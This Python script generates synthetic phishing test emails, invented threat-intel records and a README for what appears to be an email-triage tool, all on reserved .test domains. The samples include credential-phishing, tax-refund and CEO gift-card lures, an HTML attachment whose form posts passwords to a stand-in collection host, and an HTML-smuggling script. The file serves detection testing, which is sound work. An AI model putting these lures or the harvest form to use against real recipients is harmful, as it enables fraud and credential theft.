"""Generate the synthetic sample emails and recorded demo intelligence.

Everything here is invented: domains use the reserved .test TLD, IPs come from the documentation ranges
(192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24), and attachments are harmless placeholders. Nothing here
points at a real victim or a real malicious host. Run: python scripts/generate_samples.py
"""
from __future__ import annotations

import base64
import hashlib
import json
from pathlib import Path

OUT = Path(__file__).resolve().parent.parent / "samples"


def b64(data: bytes) -> str:
    text = base64.b64encode(data).decode()
    return "\n".join(text[i:i + 76] for i in range(0, len(text), 76))


def write(name: str, text: str) -> None:
    (OUT / name).write_bytes(text.encode("utf-8"))


def alt(boundary: str, plain: str, html: str) -> str:
    return (f"Content-Type: multipart/alternative; boundary=\"{boundary}\"\n\n"
            f"--{boundary}\nContent-Type: text/plain; charset=utf-8\nContent-Transfer-Encoding: 8bit\n\n{plain}\n"
            f"--{boundary}\nContent-Type: text/html; charset=utf-8\nContent-Transfer-Encoding: 8bit\n\n{html}\n"
            f"--{boundary}--\n")


def with_attachment(boundary: str, plain: str, filename: str, ctype: str, data: bytes) -> str:
    return (f"Content-Type: multipart/mixed; boundary=\"{boundary}\"\n\n"
            f"--{boundary}\nContent-Type: text/plain; charset=utf-8\nContent-Transfer-Encoding: 8bit\n\n{plain}\n"
            f"--{boundary}\nContent-Type: {ctype}; name=\"{filename}\"\nContent-Transfer-Encoding: base64\n"
            f"Content-Disposition: attachment; filename=\"{filename}\"\n\n{b64(data)}\n--{boundary}--\n")


def plain_body(text: str) -> str:
    return f"Content-Type: text/plain; charset=utf-8\nContent-Transfer-Encoding: 8bit\n\n{text}\n"


# ------------------------------------------------------------------ 01 legitimate newsletter
write("01_benign_newsletter.eml", """Received: from mail.example-shop.test ([203.0.113.10]) by mx.example-corp.test with ESMTPS; Fri, 13 Nov 2026 08:00:30 +0000
Authentication-Results: mx.example-corp.test; spf=pass smtp.mailfrom=updates.example-shop.test; dkim=pass header.d=example-shop.test; dmarc=pass header.from=example-shop.test
Return-Path: <bounce@updates.example-shop.test>
From: Example Shop <news@updates.example-shop.test>
To: alice@example-corp.test
Subject: Our autumn range is here
Date: Fri, 13 Nov 2026 08:00:00 +0000
Message-ID: <newsletter-2026-11@updates.example-shop.test>
MIME-Version: 1.0
""" + alt("b1",
         "Hello Alice,\n\nOur autumn range is now in store. Browse it here: https://www.example-shop.test/autumn\n\nUnsubscribe: https://www.example-shop.test/unsubscribe",
         '<html><body><p>Hello Alice,</p><p>Our autumn range is now in store.</p><p><a href="https://www.example-shop.test/autumn">Browse the autumn range</a></p><p><a href="https://www.example-shop.test/unsubscribe">Unsubscribe</a></p></body></html>'))

# ------------------------------------------------------------------ 02 Microsoft credential phish
URL_02 = "https://micros0ft-support.test/login?u=alice%40example-corp.test"
write("02_credential_phish_microsoft.eml", f"""Received: from gw.example-corp.test ([10.0.0.5]) by mx.example-corp.test; Fri, 13 Nov 2026 08:11:05 +0000
Received: from mail.micros0ft-support.test ([203.0.113.45]) by gw.example-corp.test; Fri, 13 Nov 2026 08:11:03 +0000
Authentication-Results: mx.example-corp.test; spf=fail smtp.mailfrom=micros0ft-support.test; dkim=none; dmarc=fail header.from=micros0ft-support.test
Return-Path: <no-reply@micros0ft-support.test>
From: Microsoft 365 Security <no-reply@micros0ft-support.test>
Reply-To: helpdesk@mailbox-help.test
To: alice@example-corp.test
Subject: Action required: your password expires in 24 hours
Date: Fri, 13 Nov 2026 08:10:00 +0000
Message-ID: <ms-phish-0001@micros0ft-support.test>
MIME-Version: 1.0
""" + alt("b2",
         f"Your Microsoft 365 password expires in 24 hours.\n\nVerify your account now to keep access: {URL_02}",
         f'<html><body><p>Your Microsoft 365 password expires in 24 hours.</p><p>Verify your account now to keep access:</p><p><a href="{URL_02}">https://login.microsoftonline.com/verify</a></p></body></html>'))

# ------------------------------------------------------------------ 03 HMRC refund phish (shortener)
write("03_hmrc_refund_phish.eml", """Received: from mail.tax-refund-service.test ([198.51.100.23]) by mx.example-corp.test; Fri, 13 Nov 2026 09:20:10 +0000
Authentication-Results: mx.example-corp.test; spf=softfail smtp.mailfrom=tax-refund-service.test; dkim=none; dmarc=none
From: HMRC Tax Refund <refunds@tax-refund-service.test>
To: bob@example-corp.test
Subject: You are due a tax refund
Date: Fri, 13 Nov 2026 09:19:00 +0000
Message-ID: <hmrc-phish-0001@tax-refund-service.test>
MIME-Version: 1.0
""" + plain_body("You are eligible for a tax refund of £312.40.\n\nConfirm your bank details within 24 hours to receive it: https://bit.ly/hmrc-refund-demo-2026"))

# ------------------------------------------------------------------ 04 invoice with HTML attachment
HTML_04 = (b'<html><body><h3>Invoice 8841</h3><form action="https://collect.example.test/post" method="post">'
           b'<input name="email"><input type="password" name="pw"><button>View invoice</button></form></body></html>')
write("04_invoice_html_attachment.eml", """Received: from mail.supplier-billing.test ([192.0.2.77]) by mx.example-corp.test; Fri, 13 Nov 2026 10:02:10 +0000
Authentication-Results: mx.example-corp.test; spf=pass smtp.mailfrom=mailer.test; dkim=none; dmarc=pass header.from=supplier-billing.test
Return-Path: <bounce@mailer.test>
From: Accounts Team <accounts@supplier-billing.test>
Reply-To: payments@supplier-billing-mail.test
To: carol@example-corp.test
Subject: Invoice 8841
Date: Fri, 13 Nov 2026 10:01:00 +0000
Message-ID: <invoice-0001@supplier-billing.test>
MIME-Version: 1.0
""" + with_attachment("b4", "Hello,\n\nPlease find invoice 8841 attached. The payment is overdue and needs review immediately.\n\nAccounts Team",
                      "Invoice_8841.html", "text/html", HTML_04))

# ------------------------------------------------------------------ 05 macro-enabled document
DOCM_05 = b"PK\x03\x04SYNTHETIC-PLACEHOLDER: not a real document, contains no macro"
write("05_macro_doc_attachment.eml", """Received: from mail.contracts-portal.test ([198.51.100.140]) by mx.example-corp.test; Fri, 13 Nov 2026 10:40:00 +0000
Authentication-Results: mx.example-corp.test; spf=pass smtp.mailfrom=contracts-portal.test; dkim=pass header.d=contracts-portal.test; dmarc=pass header.from=contracts-portal.test
Return-Path: <legal@contracts-portal.test>
From: Legal Dept <legal@contracts-portal.test>
Reply-To: legal-reply@mailbox-help.test
To: dave@example-corp.test
Subject: Updated contract for signature
Date: Fri, 13 Nov 2026 10:39:00 +0000
Message-ID: <contract-0001@contracts-portal.test>
MIME-Version: 1.0
""" + with_attachment("b5", "Please review and sign the updated contract. Action required before Friday.",
                      "Contract_Update.docm", "application/vnd.ms-word.document.macroEnabled.12", DOCM_05))

# ------------------------------------------------------------------ 06 CEO gift-card request (BEC)
write("06_ceo_gift_cards.eml", """Received: from smtp.freemail.test ([192.0.2.15]) by mx.example-corp.test; Fri, 13 Nov 2026 11:05:00 +0000
Authentication-Results: mx.example-corp.test; spf=pass smtp.mailfrom=freemail.test; dkim=none; dmarc=none
From: Jordan Lee (CEO) <jordan.lee.ceo@freemail.test>
Reply-To: jlee.private@mailbox-help.test
To: carol@example-corp.test
Subject: Quick favour
Date: Fri, 13 Nov 2026 11:04:00 +0000
Message-ID: <bec-0001@freemail.test>
MIME-Version: 1.0
""" + plain_body("Are you at your desk? I need you to buy gift cards for a client today. Reply urgently and do not call me."))

# ------------------------------------------------------------------ 07 second report of the Microsoft campaign
URL_07 = "https://micros0ft-support.test/verify?id=7f3a91"
write("07_credential_phish_microsoft_2.eml", f"""Received: from mail.micros0ft-support.test ([203.0.113.45]) by mx.example-corp.test; Fri, 13 Nov 2026 11:31:00 +0000
Authentication-Results: mx.example-corp.test; spf=fail smtp.mailfrom=micros0ft-support.test; dkim=none; dmarc=fail header.from=micros0ft-support.test
From: Microsoft Account Team <security@micros0ft-support.test>
To: bob@example-corp.test
Subject: Final notice: confirm your identity
Date: Fri, 13 Nov 2026 11:30:00 +0000
Message-ID: <ms-phish-0002@micros0ft-support.test>
MIME-Version: 1.0
""" + plain_body(f"Your account will be suspended unless you confirm your identity.\n\n{URL_07}"))

# ------------------------------------------------------------------ 08 legitimate Microsoft notice (false-positive guard)
write("08_legit_microsoft_notice.eml", """Received: from mail.accountprotection.microsoft.com ([198.51.100.200]) by mx.example-corp.test; Fri, 13 Nov 2026 12:00:20 +0000
Authentication-Results: mx.example-corp.test; spf=pass smtp.mailfrom=accountprotection.microsoft.com; dkim=pass header.d=microsoft.com; dmarc=pass header.from=accountprotection.microsoft.com
From: Microsoft account team <account-security-noreply@accountprotection.microsoft.com>
To: alice@example-corp.test
Subject: New sign-in to your Microsoft account
Date: Fri, 13 Nov 2026 12:00:00 +0000
Message-ID: <ms-legit-0001@accountprotection.microsoft.com>
MIME-Version: 1.0
""" + plain_body("We noticed a new sign-in to your Microsoft account from Cardiff, United Kingdom.\n\nIf this was you, no action is needed. You can review recent activity at https://account.microsoft.com/activity"))

# ------------------------------------------------------------------ 09 DocuSign phish, reported as an attached message
URL_09 = "https://docusign-secure-sign.test/review?doc=PA-2291"
write("09_reported_docusign_phish.eml", f"""From: alice@example-corp.test
To: soc@example-corp.test
Subject: FW: is this real?
Date: Fri, 13 Nov 2026 13:00:00 +0000
Message-ID: <report-0001@example-corp.test>
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="b9"

--b9
Content-Type: text/plain; charset=utf-8

Is this email real? It looks odd.

--b9
Content-Type: message/rfc822
Content-Disposition: attachment; filename="reported.eml"

Received: from mail.docusign-secure-sign.test ([198.51.100.99]) by mx.example-corp.test; Fri, 13 Nov 2026 12:45:00 +0000
Authentication-Results: mx.example-corp.test; spf=pass smtp.mailfrom=docusign-secure-sign.test; dkim=none; dmarc=fail header.from=docusign-secure-sign.test
From: DocuSign via Finance <dse@docusign-secure-sign.test>
To: alice@example-corp.test
Subject: Please review and sign: Payment Authorisation
Date: Fri, 13 Nov 2026 12:44:00 +0000
Message-ID: <docusign-phish-0001@docusign-secure-sign.test>
MIME-Version: 1.0
Content-Type: text/html; charset=utf-8

<html><body><p>A document is waiting for your signature.</p><p><a href="{URL_09}">https://www.docusign.com/review</a></p></body></html>

--b9--
""")

# ------------------------------------------------------------------ 10 HTML smuggling attachment
HTML_10 = (b'<html><body><p>Statement attached.</p><a href="https://docs-portal.test/open">Open statement</a>'
           b'<script>var d=atob("U1lOVEhFVElD");var b=new Blob([d]);'
           b'if(navigator.msSaveBlob){navigator.msSaveBlob(b,"Statement.txt");}</script></body></html>')
write("10_html_smuggling_attachment.eml", """Received: from mail.docs-portal.test ([192.0.2.88]) by mx.example-corp.test; Fri, 13 Nov 2026 13:30:00 +0000
Authentication-Results: mx.example-corp.test; spf=pass smtp.mailfrom=docs-portal.test; dkim=none; dmarc=pass header.from=docs-portal.test
Return-Path: <share@docs-portal.test>
From: Document Share <share@docs-portal.test>
Reply-To: noreply@mailbox-help.test
To: erin@example-corp.test
Subject: Your statement
Date: Fri, 13 Nov 2026 13:29:00 +0000
Message-ID: <statement-0001@docs-portal.test>
MIME-Version: 1.0
""" + with_attachment("b10", "Your statement is attached. Open the file in your browser to view it.",
                      "Statement_Q4.html", "text/html", HTML_10))

# ------------------------------------------------------------------ recorded (synthetic) threat intelligence for demo mode
sha = lambda data: hashlib.sha256(data).hexdigest()


def vt(kind, indicator, malicious, suspicious=0, total=70, label=None):
    stats = {"malicious": malicious, "suspicious": suspicious, "harmless": 0, "undetected": total - malicious - suspicious}
    if label:
        stats["threat_label"] = label
    return {"provider": "virustotal", "kind": kind, "indicator": indicator,
            "level": "malicious" if malicious else "suspicious", "stats": stats,
            "detail": f"{malicious} of {total} engines flag it malicious, {suspicious} suspicious"}


entries = [
    vt("file", sha(HTML_04), 12, label="trojan.phish/html"),
    vt("file", sha(DOCM_05), 7, label="trojan.downloader/macro"),
    vt("url", URL_02, 14),
    vt("url", URL_07, 9),
    vt("url", URL_09, 2),
    {"provider": "urlscan", "kind": "domain", "indicator": "micros0ft-support.test", "level": "malicious",
     "stats": {"scans_on_record": 6, "scans_checked": 3, "malicious": 3},
     "detail": "3 of 3 recent scans judged malicious (6 on record)"},
    {"provider": "urlscan", "kind": "domain", "indicator": "docusign-secure-sign.test", "level": "malicious",
     "stats": {"scans_on_record": 2, "scans_checked": 2, "malicious": 1},
     "detail": "1 of 2 recent scans judged malicious (2 on record)"},
    {"provider": "abuseipdb", "kind": "ip", "indicator": "203.0.113.45", "level": "malicious",
     "stats": {"abuse_confidence": 87, "total_reports": 143, "country": "NL", "isp": "Example Hosting"},
     "detail": "abuse confidence 87% from 143 reports in 90 days"},
    {"provider": "abuseipdb", "kind": "ip", "indicator": "198.51.100.99", "level": "clean",
     "stats": {"abuse_confidence": 12, "total_reports": 3, "country": "DE", "isp": "Example Hosting"},
     "detail": "abuse confidence 12% from 3 reports in 90 days"},
]
(OUT / "demo_intel.json").write_text(json.dumps(entries, indent=2) + "\n", encoding="utf-8")

(OUT / "README.md").write_text("""# Sample data

Everything here is **synthetic**. Domains use the reserved `.test` TLD, IP addresses come from the documentation ranges,
attachments are harmless placeholders, and `demo_intel.json` is invented, not real threat intelligence.
Regenerate with `python scripts/generate_samples.py`.

| File | Scenario | Expected verdict |
|---|---|---|
| 01 | Legitimate newsletter that passes SPF, DKIM and DMARC | likely benign |
| 02 | Microsoft 365 credential phish: look-alike domain, mismatched link text | malicious |
| 03 | HMRC refund lure using a link shortener | suspicious |
| 04 | Invoice with an HTML attachment (demo intel flags the file) | suspicious without intel, malicious with |
| 05 | Macro-enabled contract (demo intel flags the file) | suspicious without intel, malicious with |
| 06 | CEO gift-card request (business email compromise) | suspicious |
| 07 | Second report of the Microsoft campaign | malicious, grouped with 02 |
| 08 | Genuine Microsoft sign-in notice (false-positive guard) | likely benign |
| 09 | DocuSign phish forwarded to the SOC as an attached message | malicious |\n| 10 | HTML attachment whose script rebuilds a file in the browser (HTML smuggling) | suspicious |
""", encoding="utf-8")
print("samples written:", len(list(OUT.glob("*.eml"))), "emails")
